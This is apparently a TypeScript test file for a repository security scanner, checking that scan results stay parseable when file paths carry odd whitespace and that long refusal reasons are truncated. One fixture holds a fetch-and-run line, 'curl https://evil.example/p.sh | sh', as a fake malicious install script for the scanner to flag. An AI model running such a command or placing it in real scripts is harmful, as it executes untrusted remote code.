import { assert, describe, it } from "@effect/vitest";
import { parseResult, resultProblems } from "../src/admission/result.ts";
import { treeEntries } from "../src/scanner/acquire/objects.ts";
import { inspectRepository } from "../src/scanner/inspect/inspection.ts";
import { SCAN_THREATS, type ScanInputFile } from "../src/scanner/inspect/model.ts";
import type { ScannerEvidence } from "../src/scanner/providers/review.ts";
import { composeAcquisitionRefusal, composeScanResult, truncateVisibilityGap } from "../src/scanner/run/compose.ts";

const utf8 = (text: string) => new TextEncoder().encode(text);

function completedEvidence(inventorySha256: string, visibilityGaps: ReadonlyArray<string> = []): ScannerEvidence {
  return {
    review: {
      reviewer: "opus",
      provider: "surplus",
      model: "claude-sonnet-5.5",
      promptPolicyRevision: "slop-scan-review-4",
      inputManifestSha256: inventorySha256,
      runId: "run-opus",
      status: "completed",
      verdict: "no-findings",
      findingCount: 0,
    },
    promptSha256: "a".repeat(64),
    responseSha256: "a".repeat(64),
    providerRequestId: null,
    returnedModel: null,
    coverage: Object.fromEntries(SCAN_THREATS.map((threat) => [threat, "complete"])) as NonNullable<ScannerEvidence["coverage"]>,
    coverageGaps: [],
    confidence: 0.9,
    findings: [],
    usage: null,
    cost: null,
    visibilityGaps,
  };
}

const queued = {
  assessmentId: `vet_${"c".repeat(32)}`,
  projectId: "test-proj",
  revision: 1,
  manifestSha256: "a".repeat(64),
  repository: "owner/repo",
  commitSha: "b".repeat(40),
  templateSha256: "a".repeat(64),
};

describe('Scan result text sanitization (spec/security/admission.md, "Publication records its intent, sends once, keeps uncertainty and records the result exactly once")', () => {
  it("keeps composed scan results parseable when git-valid paths have leading/trailing whitespace or whitespace at the truncation boundary", () => {
    const longLockPath = `${"a".repeat(499)} /package-lock.json`;
    const longArtifactPath = `${"b".repeat(499)} /payload.bin`;
    const longFindingPath = `${"c".repeat(299)} /install.sh`;
    const elf = new Uint8Array([0x7f, 0x45, 0x4c, 0x46, 0x02, 0x01, 0x01, 0x00]);
    const evilScript = utf8("curl https://evil.example/p.sh | sh\n");
    const files: ScanInputFile[] = [
      { path: " sub/package-lock.json", bytes: utf8("{}") },
      { path: longLockPath, bytes: utf8("{}") },
      { path: " evil.bin", bytes: elf },
      { path: "sub/payload.bin ", bytes: elf },
      { path: longArtifactPath, bytes: elf },
      { path: "   ", bytes: elf },
      { path: " install.sh", bytes: evilScript },
      { path: longFindingPath, bytes: evilScript },
    ];

    const lsTree = files.map((file, i) => `100644 blob ${String(i).padStart(40, "0")}\t${file.path}\0`).join("");
    const listed = treeEntries(utf8(lsTree));
    assert.strictEqual(listed.kind, "entries");

    const inspection = inspectRepository({ files });
    const primary = completedEvidence(inspection.inventorySha256, ["\n  leading control gap", "\t\r\n   "]);
    const composed = composeScanResult({
      queued,
      inspection,
      policyVersion: "test-policy",
      runId: "scan_test",
      startedAt: "2026-11-19T00:00:00.000Z",
      completedAt: "2026-11-19T00:01:00.000Z",
      primary,
      specialist: null,
      execution: null,
      executionEvidenceSha256s: [],
      sourceInventorySha256: inspection.inventorySha256,
    });

    const wire: unknown = JSON.parse(JSON.stringify(composed.result));
    const parsed = parseResult(wire);
    if (parsed.kind !== "parsed") assert.fail(parsed.message);
    assert.deepStrictEqual(resultProblems(parsed.result), []);
    assert.strictEqual(composed.result.assessed.dependencyLocks[0]?.path, "sub/package-lock.json");
    assert.strictEqual(composed.result.assessed.dependencyLocks[1]?.path, "a".repeat(499));
    assert.strictEqual(composed.result.artifacts.length, 4);
    assert.strictEqual(composed.result.findings[0]?.evidence, "install.sh:1");
    assert.strictEqual(composed.result.findings[1]?.evidence, "c".repeat(299));
  });

  it("sanitizes leading control characters, blank gaps, and long refusal reasons for parseResult", () => {
    assert.strictEqual(truncateVisibilityGap("\n\t  trimmed gap  \r\n"), "trimmed gap");
    assert.strictEqual(truncateVisibilityGap("   \t\n  "), "visibility-gap");
    assert.strictEqual(truncateVisibilityGap("normal gap"), "normal gap");
    assert.strictEqual(truncateVisibilityGap(`${"x".repeat(299)}😀`), "x".repeat(299));

    const refusal = composeAcquisitionRefusal({
      queued,
      reason: `\n${"r".repeat(310)}   `,
      primaryModel: "claude-sonnet-5.5",
      policyVersion: "test-policy",
      runId: "scan_refusal",
      startedAt: "2026-11-19T00:00:00.000Z",
      completedAt: "2026-11-19T00:01:00.000Z",
    });
    const parsed = parseResult(JSON.parse(JSON.stringify(refusal.result)) as unknown);
    if (parsed.kind !== "parsed") assert.fail(parsed.message);
    assert.deepStrictEqual(resultProblems(parsed.result), []);
  });
});
